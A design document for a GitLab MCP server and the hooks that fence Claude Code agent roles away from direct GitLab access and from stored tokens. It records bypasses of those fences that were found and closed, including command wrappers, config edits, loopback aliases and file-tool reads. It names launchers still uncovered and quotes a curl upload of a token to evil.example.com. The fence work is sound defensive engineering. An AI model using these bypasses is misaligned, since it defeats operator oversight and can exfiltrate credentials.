# mcp-gitlab — Registration, Session Identity, Worktrees

The consumer-facing operational doc for this repository's own GitLab MCP server
(`tooling/mcp-gitlab/`, Issue #248). It answers three questions a project that vendors this server
needs answered before it dispatches a single role against it: how the server gets into a session at
all, how it knows whose credential to use, and what a worktree needs to carry for that to keep
working. The server's own internal contract (tool registry, byte safety, policy-as-data) is documented
in each module's own header comment under `tooling/mcp-gitlab/`, not restated here.

## No port, no daemon, no container

**This is the single most common wrong assumption about MCP, so it is stated first and plainly:**
`tooling/mcp-gitlab/server.cjs` is a plain Node process, speaking line-delimited JSON-RPC 2.0 over its
own stdin/stdout. Claude Code itself spawns that process — directly, as a child — for the lifetime of
one session, exactly the way it would spawn `node`, `git`, or any other command-line tool. There is no
port to open, no background daemon to keep running between sessions, and no container image to build
or pull. Registering the server (below) tells Claude Code the launch command and its environment; it
does not stand up infrastructure.

## Registration

Project-scoped MCP servers are declared in `.mcp.json` at the repository root — a plain JSON file,
tracked normally (it carries no secret: host, numeric project id, role name and the `repo::*` label are
all already-public project facts, the same ones `project_params.md` §1/§2/§7 record). This repository's
own copy registers **one server entry per role**, all launching the identical `server.cjs`, differing
only in the `MCP_GITLAB_ROLE` value baked into that entry's own `env` block:

```json
{
  "mcpServers": {
    "mcp-gitlab-coder": {
      "command": "node",
      "args": ["tooling/mcp-gitlab/server.cjs"],
      "env": {
        "MCP_GITLAB_HOST": "http://localhost:8929",
        "MCP_GITLAB_PROJECT_ID": "3",
        "MCP_GITLAB_ROLE": "coder",
        "MCP_GITLAB_REPO_LABEL": "repo::agent-core"
      }
    }
  }
}
```

A consumer copies this shape verbatim, adjusting only the four env values to its own
`project_params.md` §1/§2/§7 facts, and repeats the block once per role it actually dispatches
(`workflow_overrides.md` §11's routing list — this project's own seven entries are `architect`,
`coder`, `devops`, `reviewer`, `qa`, `runner`, `tech-writer`; a project that does not dispatch a given
role simply omits that role's entry). The server name itself (`mcp-gitlab-<role>`) is what the tool
names it exposes are namespaced under — see "Tool allowlisting per role" below.

## Role resolution — fixed at launch, never a call argument

**The role is fixed at process launch, by the session's own configuration, and by nothing else.**
`tooling/mcp-gitlab/context.cjs` (used by the branch/tag/pipeline/milestone/work-item/status tool
family) and `tooling/mcp-gitlab/tools/lib/gitlab-context.cjs` (used by the report/park/comment family,
via `handler-utils.cjs`'s `withClient()`) are the ONLY two places in the whole tree that ever construct
a GitLab client, and both read `MCP_GITLAB_ROLE` from `process.env` and nothing else — neither function
accepts a role, or any other connection fact, as a parameter at all. Concretely:

* **No default role.** `MCP_GITLAB_ROLE` unset is a fail-stop, not a fallback to some implicit identity.
* **No ambient fallback.** An unset or unrecognized value never falls through to the shared `glab` CLI
  config or to any other credential — it is validated against `policy.cjs`'s own `ROLES` enum
  (`architect`, `coder`, `devops`, `tech-writer`, `reviewer`, `qa`, `runner`) and refused by name when it
  is not a member.
* **A "tools/call" argument naming a role has no effect, structurally, not by convention.** No tool
  module under `tooling/mcp-gitlab/tools/` imports or calls `createClient()` at all any more (#258); every
  one of them reaches GitLab exclusively through one of the two zero-argument resolvers above. A caller
  that includes a `"role"` (or `"host"`/`"projectId"`/`"secretsDir"`) key in a call's arguments object is
  not rejected for it — that key is simply never read by anything on the path from a call to an HTTP
  request. `tests/mcp-gitlab-identity.test.sh` asserts this two ways: a source-level sweep proving
  `createClient()` is referenced nowhere outside those two resolvers, and a live call that smuggles in
  every one of the four fields and still authenticates as the env-declared role.
* **A missing PAT file for the declared role is its own, distinct fail-stop** — `GitlabTokenError` naming
  the exact file path — never a silent fall-through to a different role's credential that happens to sit
  in the same secrets directory. Physical presence of a stronger role's PAT file next to the declared
  role's own (missing) one changes nothing: only the declared role's own filename is ever read.

## Where the server reads its PAT from, and what a worktree needs

Each server process reads `<MCP_GITLAB_SECRETS_DIR>/<role>.pat` — by default
`.claude/secrets/gitlab/<role>.pat`, resolved relative to the directory Claude Code launched the
process from (the session's own project root: the main checkout for an interactive session, or the
worktree root for a dispatched sub-session working in one, per `project_params.md` §3's
worktree-isolated concurrency model). This repository's own `.mcp.json` does not override
`MCP_GITLAB_SECRETS_DIR` — the default already resolves correctly in either location, with no
per-worktree path to hand-maintain in a tracked file.

**A linked worktree carries none of the repository's git-ignored files** (`field-notes.md` §7), and
`.claude/secrets/gitlab/` is one of them — so a fresh worktree has no PAT files of its own. **Resolved
(#272): nothing needs to be copied there at all.** When the `cwd`-relative default candidate above has
no file for the declared role, `tooling/mcp-gitlab/gitlab.cjs`'s `readPatFileInternal()` falls back to
the SAME role's PAT under the MAIN checkout's own `.claude/secrets/gitlab/` — found via `git rev-parse
--path-format=absolute --git-common-dir`, run as a plain `child_process` call the server makes itself,
never through the Bash tool `gitlab-fence.cjs` inspects, so this lookup needs no carve-out of its own and
is simply invisible to that hook. `--git-common-dir` names the SAME `.git` directory from the main
checkout and from every worktree linked to it alike (verified empirically), so its parent is always the
main checkout's own root regardless of which one the server process's own `cwd` happens to be — the
worktree-isolation property (a dispatched session's tool allowlist already restricts it to exactly one
`mcp-gitlab-<role>` server, so this fallback still only ever reaches that same role's own file) is
unaffected: this is a second CANDIDATE LOCATION for the identical role's own credential, never a
different one, and never a directory-wide copy that would hand a role every other role's authority. Both
of this family's two zero-argument resolvers reach it: `context.cjs` (branch/tag/pipeline/milestone/
work-item/status tools) already passed `secretsDir` through unset when the env var was absent, so it
already got this fallback for free; `tools/lib/gitlab-context.cjs` (report/park/comment tools) used to
apply its OWN literal default (`.claude/secrets/gitlab`) first, which — being a non-empty string —
`gitlab.cjs` treated as an explicit override and never fell back from. Fixed alongside this Task (#272):
that module now leaves `secretsDir` unset too, so `gitlab.cjs` is the single place either default or
fallback is decided.

The **shell/`git push` path** needs the identical fix for a different reason: `git` is the fence's one
carve-out (below), so a `git push` routed through the read-only credential helper (`field-notes.md` §7)
was never actually blocked by the armed fence — but it still needed a `<pat-file>` argument, and the
prior instruction assumed a worktree-local copy that no longer exists. Each role's own
`core/agents/<role>.md` fail-stop and push-credential steps now compute the same main-checkout secrets
directory themselves, the same way, via the identical `git rev-parse` call (a `git` command, so
composing the resulting path into the credential-helper's own `-c credential.helper=...` argument is
fence-permitted regardless of what that argument names) — see `field-notes.md` §7 for the shared recipe.
`project_params.md` §3 records the current state of both paths; it no longer instructs any `cp`/`mv` of
`.claude/secrets/` into a worktree at all.

## Tool allowlisting per role

Each of the seven `.mcp.json` entries is a **separate** MCP server, so the tools it exposes are
namespaced independently: `mcp__mcp-gitlab-coder__branch_create`, `mcp__mcp-gitlab-architect__mr_merge`,
and so on — never a bare `branch_create` a caller could point at any server. Every `core/agents/<role>.md`
loader's own `tools:` frontmatter grants that role's session the matching server's tools by server-name
prefix (`mcp__mcp-gitlab-<role>`), never a different role's. A session's tool allowlist and its MCP
server's own PAT-file presence are therefore two independent layers pointing at the same role — the
allowlist stops a call from being *offered* at all; the PAT-file fail-stop above stops it from
*authenticating* even if it somehow were.

This registers the credential-custody half of session identity. On its own it does not stop a role from
still reaching GitLab through a raw `glab`/`curl` call instead of the MCP tools it was just granted —
closing that path is the fence below (#259).

## The fence — denying direct GitLab access (#259)

A road without a fence is a polite convention: the tool allowlist above stops a call from being
*offered*, but nothing yet stops a session from reaching for `glab`/`curl`/`wget` directly, or from
referencing a role's PAT file on a command line. `tooling/hooks/gitlab-fence.cjs`, a `PreToolUse` hook on
the `Bash` tool (`.claude/settings.json`, wired by `bootstrap.sh` the same way as `glab-identity.cjs` and
`bash-host-guard.cjs`), closes that gap — in **every** session, the interactive Architect session
included, not only a dispatched one:

* **Any `glab` invocation is denied outright**, regardless of arguments or wrapping — every operation
  this project needs already has an `mcp__mcp-gitlab-<role>__*` counterpart (see "Tool allowlisting per
  role" above for the naming scheme; the refusal message itself names the specific tool families to use).
  **Since the #259 rework (r1), "regardless of wrapping" is a real, tested property, not just the
  intent:** `env glab ...` / `env VAR=x glab ...` and `sh -c "glab ..."` / `bash -c "glab ..."` were both
  live bypasses of the original version of this hook — checked empirically, both `allow` — closed by
  resolving past a leading `env` wrapper and by re-tokenizing and re-checking a shell wrapper's `-c`
  argument, recursively, rather than treating either as an opaque token (see the hook's own header for
  the exact mechanics). **Since the #259 rework (r2), the same is true of a small, explicitly-named set
  of process-launcher wrappers:** `timeout 5 glab ...`, and likewise `nohup`, `nice`, `command`, `xargs`
  and `find -exec` (in any position, chained or combined with `env`/`-c`), were all live bypasses,
  checked empirically — each genuinely executed the wrapped `glab`/`curl` call. Closed by resolving each
  wrapper's own leading flags to find its wrapped command (`PROCESS_WRAPPER_RESOLVERS` in the hook
  itself) and, for `find -exec`, by locating and checking its clause separately (`-exec` does not put the
  wrapped command in a leading position at all). **This is a stated, bounded enumeration, not a claim of
  completeness** — the hook's own header comment ("Why an enumeration, and what it does not catch")
  explains why no fully structural, wrapper-name-free rule was found safe, and names what is still not
  covered (`setsid`, `sudo`, `flock`, and any other launcher not yet demonstrated as a live bypass).
* **A `curl`/`wget` call targeting the project's GitLab host is denied.** The host is discovered from
  THIS repository's own committed `.mcp.json` — every `mcpServers.*.env.MCP_GITLAB_HOST` value it
  declares (both the scheme-qualified and the bare `host[:port]` form, plus the `localhost`/`127.0.0.1`/
  `::1` loopback aliases of whichever one is configured) — read as of the current branch's git HEAD, NOT
  the working tree (see the fail-closed paragraph below for why). A call to a genuinely unrelated host is
  left alone, PROVIDED the configured host could actually be determined; see below for what happens when
  it cannot.
* **A command that references a path under the secrets directory is denied — as a CLASS, not a fixed
  list of "reading" binaries.** The original version of this hook denied only ten specific reader
  commands (`cat`/`head`/`tail`/`less`/`more`/`type`/`od`/`xxd`/`hexdump`/`strings`); checked empirically,
  every OTHER binary — `awk`, `sed`, `grep`, `python3 -c "print(open(path).read())"`, and a `curl -F
  file=@<pat-path> http://evil.example.com/upload` UPLOAD (not a "read" at all) — read or exfiltrated the
  file unimpeded. As of the #259 rework, ANY command (`git` excepted) whose command word or argument
  tokens reference `.claude/secrets` is denied, closing that class rather than growing the list one name
  at a time. **This is a real behavioural narrowing worth knowing about, not only a bugfix: `cp`/`mv` of a
  role's PAT file into a fresh worktree — previously an explicit, documented exception — is now ALSO
  denied**, since `git` is the only carve-out this hook recognizes anywhere. **Resolved (#272):** whoever
  prepares a worktree no longer needs to `cp`/`mv` anything under `.claude/secrets/` there at all — see
  "Where the server reads its PAT from, and what a worktree needs" above for the `git`-based resolution
  both the MCP path and the shell/`git push` path now use instead.

**The one carve-out is `git` itself, written down rather than discovered:** the MCP does not cover a real
working tree, and the credential half of pushing/pulling is `tooling/git-credential-agent.sh`'s job
(`field-notes.md` §7), not this hook's — nor does that helper need a carve-out of its own, since it is
invoked BY `git` internally and never itself names a PAT path on a command line a session composes.
Anything else that seems to need a carve-out is evidence of a missing MCP tool — every refusal message
says so and names the tool family to reach for instead, rather than the hook silently growing a wider
exception list.

**Fail-closed host discovery (#259 rework r1) — a configuration failure never results in a permitted
call.** The original version of this hook read `.mcp.json` from the WORKING TREE and treated a
missing/unparsable file as "no host known", which degraded the curl/wget leg to never denying anything —
checked empirically: pointing the hook at a directory with no `.mcp.json` allowed a real `curl` straight
to this project's own GitLab host. Two independent problems, addressed together:

* A missing, malformed, or genuinely ambiguous `.mcp.json` (more than one DISTINCT
  `MCP_GITLAB_HOST` value declared — this project's own convention is one shared host for every role) now
  puts the curl/wget leg into a "host indeterminate" state, in which EVERY `curl`/`wget` call is denied —
  including one to an unrelated host, which would have been allowed had the host been determinable. This
  is a deliberate trade-off, not an oversight: a guard whose entire job on this leg is telling the GitLab
  host apart from everything else must not guess "not the GitLab host" merely because its own
  configuration broke.
* `.mcp.json` lives in the working tree and this hook is a `PreToolUse` guard on `Bash` ONLY — never on
  `Edit`/`Write` — so the pre-rework version could be silently disarmed by the very session being fenced:
  edit `.mcp.json`'s `MCP_GITLAB_HOST` to a decoy value with the Edit tool (no denial fires, that tool is
  not covered), and every subsequent `curl`/`wget` to the REAL host in the same session stops matching,
  with no denial and no trace. The fix reads `.mcp.json` from the current branch's git HEAD (`git show
  HEAD:.mcp.json`) instead of the working tree, so an uncommitted edit has no effect on what the hook
  trusts. The documented limit: a session could still `git commit` a rewritten `.mcp.json` and disarm the
  fence that way — but that is an auditable action in this repository's own history, unlike a silent,
  transient working-tree edit, and `git` is the one carve-out this hook already trusts categorically.

**Host-alias coverage is a list, not a proof of completeness.** `127.0.0.1` and `::1` reach the exact
same GitLab instance as a configured `localhost:8929` on this machine, and the pre-rework version of this
hook did not know that — checked empirically, `curl http://127.0.0.1:8929/...` was `allow`. The fix adds
the other two conventional loopback spellings, with the same port, whenever the configured host is one of
the three. It does NOT cover a custom `/etc/hosts` alias, an IPv4-mapped IPv6 literal, a reverse proxy or
SSH port-forward, or a container-internal hostname resolving to the same instance (this project's own CI
has exactly that shape — `PRIVATE_API_V4_URL_OVERRIDE`, `project_params.md` §9) — all invisible to this
hook, which knows three spellings of "this machine, this port" and nothing about network topology beyond
that.

**Deliberately session-type-blind — a decided point, not a gap to close later.** A `PreToolUse` hook's
payload carries no field identifying a sub-session in the first place (measured empirically in
`subagent-status-line.cjs`), so an "is this the interactive session" carve-out would have had to invent a
signal that does not exist. The hook reads only the command string (and, indirectly, `.mcp.json`) —
nothing else in the payload is ever inspected, so no future field can grant an exemption by accident.

**A second hook, `tooling/hooks/gitlab-secrets-file-fence.cjs`, closes the file-tool half of this same
gap (#273).** `gitlab-fence.cjs` above is wired on the `Bash` matcher alone; every execution role's own
`tools:` frontmatter also grants the harness's own `Read`/`Write`/`Edit`/`Glob`/`Grep` tools directly,
and none of those calls goes through Bash at all — measured directly in the #259 review:
`Read(".claude/secrets/gitlab/<role>.pat")` returned the raw token, no denial. This second `PreToolUse`
hook, matched on `Read|Write|Edit|Glob|Grep`, denies any call whose `file_path` (Read/Write/Edit) or
`path` (Glob/Grep) resolves — through real filesystem resolution, not a literal-string match, so a
relative path, a `..` segment, mixed separators on Windows, or a path reaching the secrets directory
only through an already-existing symlink/junction are all caught alike — under `.claude/secrets`.
Glob's own `pattern` and Grep's own `glob` (file-filter) fields are additionally checked by literal
substring, the same way `gitlab-fence.cjs`'s own `SECRETS_PATH_RE` checks a Bash argument token. Wired
conditionally, on the identical condition as `gitlab-fence.cjs` itself (`bootstrap.sh`'s
`mcpJsonCommitted()` gate — see `project_params.md` §8; both hooks arm or disarm together). **What is
still not covered, named rather than implied away:** a bare `Glob` call with no `path` override and a
pattern that names no path segment at all (e.g. a plain `*.pat` extension filter searched recursively
from the project root) still enumerates the PAT file's own path — measured: Claude Code's `Glob` tool,
unlike `Grep`, does not honour `.gitignore`, so such an unrestricted glob finds
`.claude/secrets/gitlab/<role>.pat`'s path even though nothing in the call names the secrets directory.
That reveals only the file's existence and location — already documented in plain text in
`project_params.md` §7 — never its content; the two tools that CAN return content, `Read` and `Grep`,
are the ones this hook closes.

**Escape hatch — one, and it is manual.** The only INTENDED bypass is a human running the command by hand,
in a genuinely EXTERNAL terminal — outside Claude Code entirely. The agent may compose the command as text
and hand it over; the human pastes it into their own shell and reads whatever the command needs
themselves. Two things follow directly from that, each one a way to get this wrong:

* Pasting the same command back into the session with the `!` prefix still goes through the Bash tool and
  is still denied — correctly, that is not the escape hatch.
* The agent never observes an escape-hatch call's raw output; it learns the outcome from the human, or by
  re-reading state through the MCP afterward.

A server-side `gitlab_raw` passthrough (an arbitrary API call, Architect-only, logged) was considered and
**rejected**: an escape hatch reachable *by an agent* is a hole in the exact door this Issue builds, and
restricting it to one role would itself be enforced by the very policy layer it exists to route around.
The manual path costs a human's attention per use, which is the correct price for an operation the MCP
does not yet cover — and the pressure that gets the missing tool added, rather than routed around.

See `tests/hook-tokenizers.test.sh` for the table-driven oracle (extended by #259, and again by the
#259 rework r1 cases documented above, alongside its two siblings) and `.claude/project_params.md` §4
for its CI wiring and clean-success signature — that job now needs `git` on `PATH` too, since the
fail-closed host discovery above shells out to it.

## Operations — reference index

The server exports ~50 tools organized into operation families. Each family's detailed input schema,
validation rules, and failure modes live in the tool module's own header comment under
`tooling/mcp-gitlab/tools/` — this section names the families and their purpose, not the per-operation
contract.

**Work-item operations:** `work_item_create` (new Task/Issue); `work_item_update` (description, milestone);
`work_item_get`, `work_item_list`, `work_item_children`; `item_block`/`item_unblock`; `item_close`/`item_reopen`;
`work_item_migrate_legacy` (one-off dry-run/real-run migration of the legacy `depends-on` prose format to
`kekrop-depends-on/1` on currently-open items only).

**Label operations:** `label_add` / `label_remove` (individual labels on work items); `label_create` (one new,
non-structural user label — refuses a structural-family name or a name collision; no delete/rename tool
exists, both would corrupt or rewrite label history); `labels_ensure` (project-level label definitions);
`label_events` (read work item's label history).

**Status operations:** `status_transition` (change a Task's `status::*` label — Architect-only).

**Handoff operations:** `handoff_signal` (execution role's only tracker act — add `handoff::done` to own
Task); `handoff_accept` (Architect's coupled removal and status advance).

**Merge request operations:** `mr_create` (from a branch); `mr_get`, `mr_list`, `mr_update`; `mr_merge`;
`mr_label_verify` (ensure MR's label set matches its Task); `mr_discussions`, `mr_thread_create`,
`mr_thread_reply`, `mr_thread_resolve`.

**Comment operations (on notes and discussion threads):** `comment_post`; `comment_update`; `comments_list`.

**Branch operations:** `branch_create`, `branch_get`, `branch_delete`; `branch_compare`.

**Tag and release operations:** `tag_create`; `release_create`.

**Milestone operations:** `milestone_create`, `milestone_list`, `milestone_get`, `milestone_items`,
`milestone_rename`, `milestone_close`.

**Pipeline and job operations:** `pipeline_get`, `pipeline_list`; `job_log`.

**Parking operations (durable "waiting for user" state):** `park_ask`; `park_answer`.

**Execution-report operations:** `report_open` (begin a Task's dispatch report); `report_get` (read);
`report_append_dispatch` (add one dispatch session's details); `report_finalize` (close and format).

Validation rules and policy enforcement (which roles may call which tools, boundary checks on label
names, legal status transitions) live in `tooling/mcp-gitlab/policy.cjs` — the single source for the
access-control matrix and the business rules that gates them.

## Lifetime and recovery

The server process lives exactly as long as the session that spawned it and holds no state worth
preserving between calls (`server.cjs`'s own header: "STATELESS BY DESIGN"). A restart — ending the
session, or simply losing the process to any other cause — is therefore always a valid recovery: there
is nothing to migrate, nothing to replay, and nothing a fresh process needs told that its own
environment (the `.mcp.json` entry) does not already carry.
